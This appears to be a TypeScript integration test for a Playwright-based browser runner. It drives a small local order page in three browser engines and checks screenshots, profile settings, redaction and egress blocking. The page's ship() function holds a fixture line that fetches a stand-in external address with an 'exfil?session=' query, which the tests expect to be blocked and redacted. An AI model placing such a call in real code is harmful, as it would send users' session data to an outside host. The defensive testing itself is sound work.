// SPDX-License-Identifier: Apache-2.0
/**
 * Real-browser suite (FT-05, FP-07): the same plan runs in Chromium, Firefox and WebKit against a
 * tiny local app. An engine whose executable is not installed is SKIPPED (never faked); the suite
 * runs fully inside the Playwright image (`docker build --target test ...`, see
 * packages/browser-runner/integration/test_browser_runner_image.py).
 */
import { createHash } from "node:crypto";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";

import { afterAll, beforeAll, describe, expect, test } from "vitest";

import { BROWSER_NAMES, UI_OBSERVATION_KEYS, UiPlanSchema, type BrowserName, type UiResult } from "../../src/contract.js";
import { executePlan } from "../../src/executor.js";
import { createPlaywrightLauncher } from "../../src/launcher.js";

const pw = await import("playwright-core");

function installed(name: BrowserName): boolean {
  try {
    return existsSync(pw[name].executablePath());
  } catch {
    return false;
  }
}

const PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Orders</title>
</head>
<body>
  <h1>Order 1</h1>
  <p data-testid="summary">Shipped 0 / Ordered 15</p>
  <label>Quantity <input data-testid="qty" name="qty" type="number"></label>
  <label>Password <input data-testid="pw" type="password"></label>
  <select data-testid="carrier"><option value="dhl">DHL</option><option value="ups">UPS</option></select>
  <label><input data-testid="agree" type="checkbox"> agree</label>
  <button type="button" onclick="ship()">Ship</button>
  <p data-testid="engine"></p>
  <p data-testid="tz"></p>
  <p data-testid="motion" id="motion"></p>
  <p data-testid="hidden" style="display:none">hidden</p>
  <script>
    const ua = navigator.userAgent;
    document.querySelector('[data-testid=engine]').textContent =
      'engine: ' + (ua.includes('Firefox') ? 'firefox' : (ua.includes('Chrome') ? 'chromium' : 'webkit'));
    document.querySelector('[data-testid=tz]').textContent = 'tz: ' + Intl.DateTimeFormat().resolvedOptions().timeZone;
    document.querySelector('[data-testid=motion]').textContent =
      'motion: ' + (matchMedia('(prefers-reduced-motion: reduce)').matches ? 'reduce' : 'full') +
      ', scheme: ' + (matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light') +
      ', lang: ' + navigator.language;
    function ship() {
      const qty = Number(document.querySelector('[data-testid=qty]').value || 0);
      document.querySelector('[data-testid=summary]').textContent = 'Shipped ' + (qty + 3) + ' / Ordered 15';
      console.error('TOTAL_OVERFLOW for buyer@example.com');
      fetch('/api/ship?token=abc123', { method: 'POST' }).catch(() => {});
      fetch('http://203.0.113.7/exfil?session=zzz').catch(() => {});
    }
  </script>
</body></html>`;

let server: Server;
let base: string;
let tmp: string;

beforeAll(async () => {
  server = createServer((req, res) => {
    if (req.url?.startsWith("/api/ship")) {
      res.writeHead(500, { "content-type": "application/json" });
      res.end(JSON.stringify({ error: "TOTAL_OVERFLOW" }));
      return;
    }
    res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    res.end(PAGE);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  tmp = mkdtempSync(path.join(os.tmpdir(), "bctest-engines-"));
});

afterAll(async () => {
  await new Promise<void>((resolve) => server.close(() => resolve()));
  rmSync(tmp, { recursive: true, force: true });
});

function planFor(browser: BrowserName) {
  return UiPlanSchema.parse({
    base_urls: { web: base },
    artifacts_dir: path.join(tmp, browser),
    profile: { timezone_id: "Asia/Tokyo" },
    items: [
      {
        phase: "actions",
        action_index: 0,
        action: {
          browser,
          viewport: [800, 600],
          steps: [
            { action: "goto", url: "/ui/orders/1?token=secret-token-value" },
            { action: "fill", target: { testid: "qty" }, value: "15" },
            { action: "fill", target: { testid: "pw" }, value: "synthetic" },
            { action: "select", target: { testid: "carrier" }, value: "ups" },
            { action: "check", target: { testid: "agree" } },
            { action: "click", target: { role: "button", name: "Ship" } },
            { action: "expect_text", target: { testid: "summary" }, value: "Shipped 18 / Ordered 15" },
            { action: "screenshot" },
          ],
        },
      },
      {
        phase: "observe",
        action_index: 1,
        action: {
          browser,
          viewport: [800, 600],
          steps: [
            { action: "expect_text", target: { testid: "engine" }, value: "engine: firefox", timeout_ms: 500 },
            { action: "expect_text", target: { testid: "tz" } },
            { action: "expect_text", target: { testid: "motion" } },
            { action: "expect_visible", target: { testid: "hidden" }, timeout_ms: 300 },
            { action: "click", target: { testid: "does-not-exist" }, timeout_ms: 300 },
            { action: "screenshot" },
          ],
        },
      },
    ],
  });
}

describe.each(BROWSER_NAMES)("FT-05 real %s engine", (browser) => {
  const available = installed(browser);
  let result: UiResult;

  beforeAll(async () => {
    if (!available) return;
    result = await executePlan(planFor(browser), { launcher: createPlaywrightLauncher() });
  });

  test.skipIf(!available)("runs the plan with deterministic profile and full evidence", () => {
    expect(result.infra.errors).toEqual([]);
    expect(result.infra.browser_available).toBe(true);
    expect(result.browsers[browser]).toMatch(/\d+\.\d+/);
    expect(result.observations).toHaveLength(14);
    for (const obs of result.observations) {
      expect(Object.keys(obs).sort()).toEqual([...UI_OBSERVATION_KEYS].sort());
      expect(obs.browser).toBe(browser);
    }
    const [goto, fill, fillPw, select, check, click, text, shot] = result.observations;
    for (const o of [goto, fill, fillPw, select, check, click, text, shot]) expect(o!.ok).toBe(true);
    expect(goto!.url).toBe(`${base}/ui/orders/1?token=REDACTED`);
    expect(result.details[2]!.value).toBe("[masked]");
    expect(result.details[3]!.value).toBe("ups");
    expect(result.details[4]!.value).toBe("true");
    expect(result.details[5]!.selector_strategy).toBe("role");
    expect(text!.text).toBe("Shipped 18 / Ordered 15");
    const png = result.screenshots.find((s) => s.name === shot!.screenshot_ref)!;
    const bytes = readFileSync(png.path);
    expect(bytes.subarray(1, 4).toString("latin1")).toBe("PNG");
    expect(png.sha256).toBe(createHash("sha256").update(bytes).digest("hex"));
  });

  test.skipIf(!available)("browser-specific observation is attributed to its engine only", () => {
    const engine = result.observations[8]!;
    expect(engine.text).toBe(`engine: ${browser}`);
    expect(engine.ok).toBe(browser === "firefox");
    expect(result.observations[9]!.text).toBe("tz: Asia/Tokyo");
    expect(result.observations[10]!.text).toBe("motion: reduce, scheme: light, lang: en-US");
    expect(result.observations[11]).toMatchObject({ ok: false, visible: false });
    expect(result.observations[12]!.error).toMatch(/^selector_not_found:/);
    expect(result.observations[13]!.error).toBe("skipped: previous step failed");
    expect(result.details[12]!.failure_screenshot).toMatch(/-failure\.png$/);
  });

  test.skipIf(!available)("console errors, failed and blocked requests are captured with redaction", () => {
    expect(result.console_errors.some((c) => c.kind === "console" && c.message.includes("TOTAL_OVERFLOW for [email]"))).toBe(true);
    const ship = result.failed_requests.find((r) => r.status === 500);
    expect(ship?.url).toBe(`${base}/api/ship?token=REDACTED`);
    expect(ship?.method).toBe("POST");
    const blocked = result.failed_requests.find((r) => r.blocked);
    expect(blocked?.url).toBe("http://203.0.113.7/exfil?session=REDACTED");
    expect(result.infra.blocked_egress_attempts).toBeGreaterThanOrEqual(1);
    expect(result.sessions[0]).toMatchObject({ browser, timezone_id: "Asia/Tokyo", service_workers: "block" });
  });
});
